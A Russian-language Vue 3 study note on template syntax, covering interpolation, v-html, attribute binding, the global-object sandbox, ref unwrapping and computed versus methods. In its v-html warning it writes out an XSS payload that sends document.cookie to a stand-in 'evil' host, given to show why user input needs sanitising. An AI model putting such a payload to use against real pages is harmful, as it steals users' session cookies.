---
type: note
tags:
  - vue/core
level: middle
status: stable
verified: 2026-12-13
vue_version: "3.5.47"
---

# Синтаксис шаблонов и привязка данных

Шаблон Vue — это декларативное описание DOM, которое компилируется в render-функцию. Внутри шаблона доступен ограниченный JavaScript: интерполяция, привязка атрибутов и директивы. Границы этого «ограниченного JS» важнее, чем кажется: они определяют, что вообще можно выразить в разметке, а что обязано уехать в `computed`.

> [!info] Актуально на декабрь 2026: Vue 3.5.47 (stable), Vue 3.6.0-rc (Vapor Mode).

Схема: путь шаблона — от разметки и выражений до VNode, DOM и обратного обновления.

```mermaid
flowchart TD
  A["Шаблон .vue: интерполяция, v-bind, v-if, v-for"] --> B["Парсер: разметка превращается в AST"]
  B --> C["Трансформации: hoisting, patch flags, блоки"]
  C --> D["Codegen: генерируется render-функция"]
  D --> E["Вызов render(): дерево VNode"]
  E --> F["Патч: VNode превращается в реальный DOM"]
  G["Реактивные данные: ref, reactive, computed"] -.->|"чтение при первом рендере"| E
  H["Мутация данных"] -->|"trigger: эффект помечен грязным"| E
```

## Интерполяция текста

```vue
<script setup lang="ts">
import { ref } from 'vue'

const msg = ref('Привет')
const html = ref('<b>жирный</b>')
</script>

<template>
  <span>Сообщение: {{ msg }}</span>

  <!-- v-once: интерполяция вычисляется один раз и больше не обновляется -->
  <span v-once>Статично: {{ msg }}</span>

  <!-- v-text: то же, что {{ }}, но затирает всё содержимое элемента -->
  <span v-text="msg"></span>
</template>
```

`{{ }}` экранирует HTML: символы `<` и `>` выводятся как текст. Двойные фигурные скобки работают только в текстовых узлах — внутри атрибутов их использовать нельзя.

## Сырой HTML и XSS

`v-html` записывает значение в `innerHTML` без экранирования и **без компиляции** как шаблона Vue.

```vue
<template>
  <!-- ⚠️ только для доверенного HTML -->
  <article v-html="html"></article>
</template>
```

> [!danger] Никогда не передавайте в `v-html` пользовательский ввод. Это прямая XSS-уязвимость: `<img src=x onerror="fetch('https://evil/?'+document.cookie)">` выполнится. Санитайзер (DOMPurify) обязателен, если контент приходит извне. Подробнее — [[Security: XSS, CSRF & CSP]].

`scoped`-стили не применяются к содержимому `v-html`: этот HTML не проходит через компилятор шаблонов и не получает `data-v-*` атрибут. Стилизовать можно через `:deep()` или глобальные классы.

## Привязка атрибутов

```vue
<script setup lang="ts">
import { ref } from 'vue'

const id = ref('main')
const isDisabled = ref(false)
const url = ref<string | null>(null)
</script>

<template>
  <div v-bind:id="id"></div>
  <div :id="id"></div>

  <!-- same-name shorthand: :id эквивалентно :id="id" (Vue 3.4+) -->
  <div :id></div>

  <button :disabled="isDisabled">Кнопка</button>

  <!-- null и undefined удаляют атрибут из DOM -->
  <a :href="url">ссылка</a>
</template>
```

Boolean-атрибуты (`disabled`, `checked`, `readonly`) включаются при truthy-значении и при пустой строке; при остальных falsy — отсутствуют. Обычные атрибуты при `false` рендерятся как `attr="false"`, если свойство не булево.

## Выражения, а не statements

В привязке допустимо **одно выражение** — то, что можно поставить после `return`.

```vue
<template>
  <!-- ✅ выражения -->
  {{ number + 1 }}
  {{ ok ? 'YES' : 'NO' }}
  {{ message.split('').reverse().join('') }}
  {{ user?.profile?.name ?? 'Аноним' }}
  <div :id="`list-${id}`"></div>

  <!-- ❌ statements не работают -->
  {{ var a = 1 }}
  {{ if (ok) { return message } }}
</template>
```

Управляющие конструкции выражаются тернарниками, `&&`, `||` и `??`. Циклы — через `v-for`. Объявления переменных — в `script`.

Функции в привязках вызываются **на каждом обновлении компонента**, поэтому они должны быть чистыми: без запросов, мутаций и побочных эффектов.

## Ограничения шаблонов: песочница глобальных объектов

Выражения шаблона выполняются в песочнице. Доступен только белый список встроенных глобалов: `Math`, `Date`, `JSON`, `Number`, `String`, `Array`, `Object`, `Boolean`, `RegExp`, `Map`, `Set`, `Intl`, `BigInt`, `Symbol`, `Error`, `console`, `parseInt`, `parseFloat`, `isNaN`, `isFinite`, `decodeURI`, `encodeURI` и их `*Component`-варианты, а также `Infinity`, `NaN`, `undefined`.

```vue
<template>
  <!-- ✅ работает -->
  {{ Math.round(price * 1.2) }}
  {{ new Date(ts).toLocaleDateString('ru-RU') }}

  <!-- ❌ window, localStorage, пользовательские глобалы — недоступны -->
  {{ localStorage.getItem('token') }}
  {{ window.innerWidth }}
</template>
```

Обходные пути:

- импортировать функцию в `<script setup>` и вызывать её;
- положить значение в `ref`/`computed`;
- расширить песочницу через `app.config.globalProperties` (глобально, не рекомендуется для прикладного кода).

Ограничение — не баг, а защита: шаблон не должен иметь доступа к произвольным объектам страницы.

## Разворачивание ref в шаблоне

В шаблоне `ref` разворачивается автоматически — `{{ count }}`, а не `{{ count.value }}`. Правило действует для **верхнего уровня** контекста рендера.

```vue
<script setup lang="ts">
import { ref, reactive, computed } from 'vue'

const count = ref(0)
const user = reactive({ name: 'Аня', age: 30 })
const tags = ref<string[]>(['vue'])
const wrapper = { inner: ref('значение') }
</script>

<template>
  {{ count }}          <!-- 0, ref развёрнут -->
  {{ user.name }}      <!-- reactive-свойство -->

  <!-- ref внутри массива НЕ разворачивается: нужен .value -->
  {{ tags[0] }}

  <!-- ref внутри plain-объекта остаётся ref'ом: методы значения недоступны -->
  <!-- ❌ упадёт в рантайме: у ref нет toUpperCase -->
  {{ wrapper.inner.toUpperCase() }}
</template>
```

В `<script setup>` разворачивание делает компилятор: он превращает `count` в `count.value` в сгенерированном коде. В Options API `setup()` возвращает объект, и прокси экземпляра разворачивает его верхнеуровневые ref'ы.

> [!tip] Внутри `reactive()` ref-свойства разворачиваются при доступе — это поведение прокси, а не шаблона. Не путайте два механизма.

## computed vs method

```vue
<script setup lang="ts">
import { ref, computed } from 'vue'

const items = ref([3, 1, 2])

// ✅ кешируется: пересчёт только при изменении items
const sorted = computed(() => [...items.value].sort((a, b) => a - b))

// ❌ вызывается на каждый рендер, даже если items не менялся
function sortedMethod() {
  return [...items.value].sort((a, b) => a - b)
}
</script>

<template>
  <span>{{ sorted }}</span>
  <span>{{ sortedMethod() }}</span>
  <button @click="items.push(0)">Добавить</button>
</template>
```

| | `computed` | Метод |
|---|---|---|
| Кеширование | Да, по зависимостям | Нет |
| Когда пересчитывается | При изменении зависимостей | При каждом рендере |
| Побочные эффекты | Запрещены | Запрещены (в шаблоне) |
| Где использовать | Производные данные | Обработчики событий |

Правило: если функция вызывается из шаблона и что-то вычисляет — это `computed`. Метод в шаблоне уместен только как обработчик события.

## Style guide по выражениям

- **Одна строка — одно выражение.** `{{ a ? b ? c : d : e }}` нечитаемо, вынесите в `computed`.
- **Никаких побочных эффектов.** `{{ items.push(x) }}` вызовет бесконечный цикл обновлений.
- **Никаких тяжёлых вычислений.** `v-if="list.filter(...).length"` пересчитывается на каждом рендере.
- **Именованные предикаты.** `v-if="isEligible(user)"` лучше, чем `v-if="user.age >= 18 && user.status === 'active' && !user.banned"`.
- **Форматирование — в фильтр-функции.** `{{ formatPrice(total) }}` вместо цепочки `.toFixed(2).replace(...)` в разметке.
- **`v-pre`** отключает компиляцию внутри элемента — полезно для демонстрации кода в документации.

## Связанное

[[Conditional Rendering]] · [[List Rendering & key]] · [[Class & Style Bindings]] · [[Arguments & Modifiers]] · [[computed]]
